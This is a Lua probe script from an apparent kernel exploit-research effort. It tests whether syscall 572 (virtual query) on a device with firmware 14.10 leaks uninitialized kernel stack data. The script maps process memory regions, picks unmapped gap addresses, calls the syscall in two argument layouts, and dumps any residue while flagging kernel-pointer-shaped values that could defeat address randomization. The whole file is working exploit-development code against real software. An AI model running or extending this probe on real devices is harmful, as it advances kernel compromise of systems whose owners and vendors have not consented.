-- CRASH_CLASS: LOW
-- PROBE p825: #572 sys_virtual_query kernel-stack stale-leak device test
--
-- prior art:
--   SYSCALLS/MEMCORRUPT_FINDINGS.md - #572 PLAUSIBLE (MED): gap/unmapped
--     branch leaves uStack_d8 un-bzero'd; filler FUN_80cde2f0 calls
--     FUN_80cdd280 discarding return; 2 early-error returns BEFORE the
--     bzero leave struct uninitialized; handler copies stale source
--     quadwords to dest and copyout min(0x48, user_len).
--   results/54i (2026-10-18): 572 measured on 14.10 with (outbuf, cmd,
--     size) layout -> returns 0 but EMPTY buffers cmds 0-5. The cmds 0-5
--     are the MAPPED branches - the GAP/UNMAPPED branch was never probed!
--   docs/FAULT_CODE_ORACLE_14_10.md - kernel base measured per-boot on
--     14.10; the leak candidates would be kernel pointers on the stack.
--
-- The #572 mechanism fires when the query hits the GAP/UNMAPPED region
-- branch (the code path that fills via cdd280's error returns). On
-- device: query addresses that are NOT mapped in the process (the gap
-- between regions) - the 674 sys_virtual_query_all already mapped 317
-- regions on 14.10; the gaps BETWEEN them are the unmapped targets.
--
-- Layout (54i banked): syscall 572(outbuf, cmd, size)? or (addr, outbuf,
--   size)? - the P3 doc says handler reads (addr, len, outbuf) shape.
--   We test BOTH layouts on the gap address.
--
-- Expected if leak fires: the buffer carries NON-ZERO garbage bytes
-- (kernel stack residue - potentially kernel pointers 0xFFFFFFFF8xxx or
-- heap pointers 0x1000xxxxxxxx).

print("=== PROBE P825: #572 gap-branch stale-stack leak ===")
print("")

syscall.resolve({
    sc_getpid = 20,
})

local function to_num(v)
    if type(v) == "table" and v.tonumber then return v:tonumber() end
    return tonumber(v) or 0
end
local function make_syscall(num)
    local t = {}
    for k, v in pairs(syscall.pipe) do t[k] = v end
    t.syscall_no = num
    setmetatable(t, getmetatable(syscall.pipe))
    return t
end
local function hexn(v) return string.format("0x%x", to_num(v)) end

local sc_572 = make_syscall(572)
local sc_674 = make_syscall(674)   -- virtual_query_all (region enumeration)
local sc_getpid = make_syscall(20)

print("pid = " .. to_num(sc_getpid()))

-- First: enumerate the process VM regions via 674 to find the GAPS
-- (unmapped address ranges between mapped regions).
print("")
print("--- Step A: enumerate process VM map via 674 (banked 55f layout) ---")
local mapbuf = memory.alloc(72 * 512 + 0x100)
local countp = memory.alloc(16)
memory.write_qword(countp, 0)
local ok674 = pcall(function()
    sc_674(uint64(mapbuf), uint64(72), uint64(512), uint64(countp), uint64(0x40000000))
end)
local region_count = to_num(memory.read_qword(countp))
print("674 ok=" .. tostring(ok674) .. " regions=" .. region_count)

-- The banked 674 record layout: +0x00 start, +0x08 end, +0x18 prot,
-- +0x20 name (72-byte records, 317 regions on 14.10)
-- Extract the first region's start/end to derive gap addresses.
local REGION_STRIDE = 72
local regions = {}
for idx = 0, 40 do
    local base_off = idx * REGION_STRIDE
    local start_va = to_num(memory.read_qword(mapbuf + base_off))
    local end_va   = to_num(memory.read_qword(mapbuf + base_off + 8))
    if start_va == 0 or end_va == 0 then break end
    if end_va > start_va then
        regions[#regions+1] = {s = start_va, e = end_va}
    end
end
print("regions parsed: " .. #regions)
for i, r in ipairs(regions) do
    if i <= 8 then
        print(string.format("  region %d: 0x%x - 0x%x", i, r.s, r.e))
    end
end

-- Gap targets: (a) address BELOW the first region start (query addr
-- below first region with flag bit0 clear = cdd280 early-return #2),
-- (b) address just ABOVE the first region's end if gap exists.
local gap_targets = {}
if #regions >= 1 then
    gap_targets[#gap_targets+1] = regions[1].s - 0x1000    -- below first region
    gap_targets[#gap_targets+1] = regions[1].e + 0x100     -- just above first
end
if #regions >= 2 then
    gap_targets[#gap_targets+1] = regions[1].e + 0x1000    -- mid-gap
end
gap_targets[#gap_targets+1] = 0x100000000000          -- far unmapped
gap_targets[#gap_targets+1] = 0x300000000000          -- far unmapped 2

print("")
print("--- Step B: 572 on gap/unmapped targets (both layouts) ---")
local LEAKBUF = 0x200
local outbuf = memory.alloc(LEAKBUF)
local lenbuf = memory.alloc(8)

for gi, target in ipairs(gap_targets) do
    print("")
    print("target[" .. gi .. "] = " .. hexn(target))
    -- zero the outbuf first so stale bytes stand out
    for off = 0, LEAKBUF - 8, 8 do
        memory.write_qword(outbuf + off, 0)
    end

    -- layout 1: (outbuf, cmd, size) - 54i banked shape
    memory.write_dword(lenbuf, LEAKBUF)
    local rv1 = nil
    local ok1 = pcall(function()
        rv1 = to_num(sc_572(uint64(outbuf), uint64(0), uint64(LEAKBUF)))
    end)
    local nonzero1 = 0
    if ok1 then
        for off = 0, 0x48, 8 do
            if to_num(memory.read_qword(outbuf + off)) ~= 0 then
                nonzero1 = nonzero1 + 1
            end
        end
    end
    print(string.format("  layout1 (outbuf,cmd,size): ok=%s rv=%s nonzero_qwords=%d",
        tostring(ok1), hexn(rv1 or -1), nonzero1))
    if nonzero1 > 0 then
        local hexdump = {}
        for off = 0, 0x48, 8 do
            hexdump[#hexdump+1] = hexn(memory.read_qword(outbuf + off))
        end
        print("  LEAK-STYLE DUMP: " .. table.concat(hexdump, " "))
        -- address the qwords as potential kernel pointers
        for _, q in ipairs(hexdump) do
            local v = tonumber(q)
            if v and v >= 0xFFFFFFFF80000000 and v <= 0xFFFFFFFFFFFFFFFF then
                print("    *** KERNEL-SHAPE VALUE: " .. q)
            end
        end
    end

    -- layout 2: (addr, outbuf, size) - P3 doc shape
    for off = 0, LEAKBUF - 8, 8 do
        memory.write_qword(outbuf + off, 0)
    end
    local rv2 = nil
    local ok2 = pcall(function()
        rv2 = to_num(sc_572(uint64(target), uint64(outbuf), uint64(LEAKBUF)))
    end)
    local nonzero2 = 0
    if ok2 then
        for off = 0, 0x48, 8 do
            if to_num(memory.read_qword(outbuf + off)) ~= 0 then
                nonzero2 = nonzero2 + 1
            end
        end
    end
    print(string.format("  layout2 (addr,outbuf,size): ok=%s rv=%s nonzero_qwords=%d",
        tostring(ok2), hexn(rv2 or -1), nonzero2))
    if nonzero2 > 0 then
        local hexdump2 = {}
        for off = 0, 0x48, 8 do
            hexdump2[#hexdump2+1] = hexn(memory.read_qword(outbuf + off))
        end
        print("  LEAK-STYLE DUMP: " .. table.concat(hexdump2, " "))
        for _, q in ipairs(hexdump2) do
            local v = tonumber(q)
            if v and v >= 0xFFFFFFFF80000000 and v <= 0xFFFFFFFFFFFFFFFF then
                print("    *** KERNEL-SHAPE VALUE: " .. q)
            end
        end
    end
end

print("")
print("=== P825 complete ===")
